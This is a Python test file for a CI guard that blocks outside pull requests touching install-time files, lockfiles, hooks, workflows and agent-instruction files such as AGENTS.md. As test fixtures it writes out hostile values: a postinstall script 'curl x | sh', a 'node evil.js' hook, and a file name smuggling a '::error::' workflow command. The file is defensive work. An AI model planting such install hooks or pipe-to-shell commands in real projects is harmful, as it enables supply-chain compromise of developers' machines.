"""Self-check for pr-outside-files.py: python3 tools/pr-outside-files-test.py"""

import contextlib
import importlib.util
import io
import json
import pathlib
import sys

sys.dont_write_bytecode = True

spec = importlib.util.spec_from_file_location("guard", pathlib.Path(__file__).with_name("pr-outside-files.py"))
guard = importlib.util.module_from_spec(spec)
spec.loader.exec_module(guard)

REPO = "leepokai/Codync"
PACKAGE = {"name": "desktop", "scripts": {"dev": "node tools/dev.mjs", "test": "node --test src/*.test.ts"},
           "dependencies": {"react": "19.0.0"}}


def with_changes(**changes):
    manifest = json.loads(json.dumps(PACKAGE))
    for key, value in changes.items():
        target, _, name = key.partition("__")
        if name:
            manifest[target][name] = value
        else:
            manifest[target] = value
    return json.dumps(manifest)


def check(files, base=None, head=None):
    """Blocked paths of a file list; base/head map a package.json's path to its text on that side."""
    def read(path, side):
        return {"base": base or {}, "head": head or {}}[side].get(path)
    return [path for path, _ in guard.problems(files, read)]


def modified(name, **extra):
    return {"filename": name, "status": "modified", **extra}


# Who is outside: anyone but the repository's owner, whatever the case of the login.
assert not guard.outside("leepokai", REPO) and not guard.outside("LeePokai", REPO)
assert guard.outside("someone", REPO) and guard.outside("dependabot[bot]", REPO)
# Dependabot is GitHub's app only with both its login and the Bot type: a user can't take either.
assert guard.dependabot("dependabot[bot]", "Bot") and guard.dependabot("Dependabot[bot]", "Bot")
assert not guard.dependabot("dependabot[bot]", "User") and not guard.dependabot("dependabot", "Bot")
assert not guard.dependabot("renovate[bot]", "Bot")

# Ordinary source, tests and docs pass.
assert check([modified("host/src/chat/a.rs"), modified("apps/desktop/src/renderer/App.tsx"),
              modified("docs/guides/x.md"), modified("apps/ios/Kit/Tests/CodyncKitTests/AT.swift")]) == []

# An outside PR adding a postinstall fails; so does one adding a dependency.
desktop = "apps/desktop/package.json"
base = {desktop: json.dumps(PACKAGE)}
assert check([modified(desktop)], base, {desktop: with_changes(scripts__postinstall="curl x | sh")}) == [desktop]
assert check([modified(desktop)], base, {desktop: with_changes(scripts__pretest="node evil.js")}) == [desktop]
assert check([modified(desktop)], base, {desktop: with_changes(dependencies__lodash="4.17.21")}) == [desktop]
assert check([modified(desktop)], base, {desktop: with_changes(packageManager="pnpm@9.0.0")}) == [desktop]
# Editing an ordinary script passes, or adding or removing one: npm runs it only when asked.
assert check([modified(desktop)], base, {desktop: with_changes(scripts__test="node --test src/**/*.test.ts")}) == []
assert check([modified(desktop)], base, {desktop: with_changes(scripts__lint="eslint .")}) == []
# So does editing words about the package, which nothing acts on.
assert check([modified(desktop)], base, {desktop: with_changes(description="x", keywords=["codync"])}) == []
# Any other key counts, known or not: electron-builder's hooks, bun's trusted packages, the version, the entry point.
for key, value in [("build", {"afterSign": "x.js"}), ("trustedDependencies", ["x"]), ("version", "2.0.0"),
                   ("main", "evil.js"), ("pnpm", {"onlyBuiltDependencies": ["x"]})]:
    assert check([modified(desktop)], base, {desktop: with_changes(**{key: value})}) == [desktop], key
# A new or deleted package.json is all install-time; one that doesn't parse can't be passed.
assert check([{"filename": "web/new/package.json", "status": "added"}], {}, {"web/new/package.json": "{}"}) \
    == ["web/new/package.json"]
assert check([{"filename": desktop, "status": "removed"}], base, {}) == [desktop]
try:
    check([modified(desktop)], base, {desktop: "{"})
    raise AssertionError("a broken package.json passed")
except guard.Incomplete:
    pass
# A package.json renamed or copied, or a file renamed to or from one, is blocked whole: unchanged keys or not, where
# its dependencies and install scripts apply moves.
for old, new in [("apps/desktop/manifest.json", desktop), (desktop, "apps/desktop/manifest.json"),
                 (desktop, "web/package.json")]:
    for status in ("renamed", "copied"):
        assert check([{"filename": new, "previous_filename": old, "status": status}], {old: json.dumps(PACKAGE)},
                     {new: json.dumps(PACKAGE)}) == [new], (old, new, status)
# A package.json in a folder that is blocked anyway (tools/) is blocked whole.
assert check([modified("tools/agent-upstream/package.json")]) == ["tools/agent-upstream/package.json"]

# Lockfiles, manifests, build scripts, wrappers, vendored crates, hooks, CI and what steers agents: blocked whole,
# added, changed, removed or renamed away, in any letter case.
for path in ["apps/desktop/package-lock.json", "marketing/app-store-screenshots/bun.lock", "host/Cargo.toml",
             "host/Cargo.lock", "host/vendor/noq-udp/build.rs", "host/crates/x/build.rs",
             "apps/android/app/build.gradle.kts", "apps/android/settings.gradle.kts",
             "apps/android/gradle/libs.versions.toml", "apps/android/gradle/wrapper/gradle-wrapper.jar",
             "apps/android/gradlew", "apps/android/gradlew.bat", "apps/ios/Kit/Package.swift",
             "apps/Codync.xcodeproj/project.xcworkspace/xcshareddata/swiftpm/Package.resolved",
             "apps/Codync.xcodeproj/xcshareddata/xcschemes/iOS.xcscheme", "apps/project.yml", "tools/swift-plugins.json",
             "packaging/cua-driver/fetch.mjs", "apps/desktop/tools/native-host.mjs", "apps/desktop/electron.vite.config.ts",
             ".githooks/pre-commit", ".husky/pre-commit", "lefthook.yml", ".github/workflows/x.yml",
             ".github/actions/a/action.yml", ".gitattributes", ".gitmodules", ".cargo/config.toml",
             "host/rust-toolchain.toml", ".vscode/tasks.json", ".devcontainer/devcontainer.json", "Makefile",
             "AGENTS.md", "web/AGENTS.md", "CLAUDE.md", "REVIEW.md", ".greptile/config.json", ".claude/settings.json",
             ".agents/skills/x/SKILL.md", ".mcp.json", ".codex/config.toml", "ci/run.sh", ".GitHooks/pre-commit",
             "apps/desktop/npm-shrinkwrap.json", "marketing/app-store-screenshots/bunfig.toml", "web/.pnpmfile.cjs",
             "pnpm-workspace.yaml", ".yarnrc.yml", "apps/desktop/electron-builder.yml",
             "apps/desktop/electron-builder.dev.yml",
             # Symlinks named like a blocked folder.
             "host/.cargo", ".githooks", "apps/desktop/tools", ".claude"]:
    for status in ("added", "modified", "removed"):
        assert check([{"filename": path, "status": status}]) == [path], (path, status)
# A rename out of a blocked path counts, as does one into it.
assert check([{"filename": "docs/x.sh.txt", "previous_filename": ".githooks/pre-push", "status": "renamed"}]) \
    == [".githooks/pre-push"]
assert check([{"filename": ".githooks/pre-push", "previous_filename": "docs/x.txt", "status": "renamed"}]) \
    == [".githooks/pre-push"]

# A file name is the author's text: printed without control characters, so it can't start a workflow command.
assert guard.shown("a\n::error::x\x1b") == "a?::error::x?"

# The maintainer's PR is never fetched or blocked.
guard.fetch = lambda *a: (_ for _ in ()).throw(AssertionError("fetched a maintainer PR"))
import os  # noqa: E402


def run_main():
    """guard.main()'s exit code and output, kept off stdout: a `::error::` line printed here would become a real
    failure annotation on this check's CI job."""
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        code = guard.main()
    return code, out.getvalue()


os.environ.update(GITHUB_REPOSITORY=REPO, PR_NUMBER="1", PR_AUTHOR="leepokai")
assert run_main()[0] == 0

# An outside PR: blocked files exit 1, a list GitHub cut short exits 2, clean files exit 0; the first two annotate.
os.environ["PR_AUTHOR"] = "someone"
os.environ.pop("GITHUB_STEP_SUMMARY", None)
guard.fetch = lambda *a: ([modified("apps/desktop/package-lock.json")], None)
code, out = run_main()
assert code == 1 and "::error::Thanks for the pull request!" in out, out
guard.fetch = lambda *a: (_ for _ in ()).throw(guard.Incomplete("GitHub listed 3000 of 3500 files"))
code, out = run_main()
assert code == 2 and "::error::Can't check this pull request's files: GitHub listed 3000 of 3500 files" in out, out
guard.fetch = lambda *a: ([modified("host/src/a.rs")], None)
code, out = run_main()
assert code == 0 and "::error::" not in out, out

# Dependabot's PR: its lockfiles, manifests and workflow bumps pass, and so do our fixes pushed onto its branch; a file
# that steers agents or reviewers still fails, renamed into place or not.
os.environ.update(PR_AUTHOR="dependabot[bot]", PR_AUTHOR_TYPE="Bot")
guard.fetch = lambda *a: ([modified("apps/desktop/package-lock.json"), modified("apps/desktop/package.json"),
                           modified("host/Cargo.lock"), modified(".github/workflows/host.yml"),
                           modified("apps/android/gradle/libs.versions.toml"), modified("tools/x.mjs")], None)
code, out = run_main()
assert code == 0 and "::error::" not in out, out
for steer in [modified("AGENTS.md"), modified(".claude/workflows/x.js"),
              {"filename": "docs/x.md", "status": "renamed", "previous_filename": "REVIEW.md"}]:
    guard.fetch = lambda *a, f=steer: ([modified("host/Cargo.lock"), f], None)
    code, out = run_main()
    assert code == 1 and "::error::" in out, (steer, out)
# The same login with a user's type is anyone else's PR.
os.environ["PR_AUTHOR_TYPE"] = "User"
guard.fetch = lambda *a: ([modified("apps/desktop/package-lock.json")], None)
assert run_main()[0] == 1

print("ok")
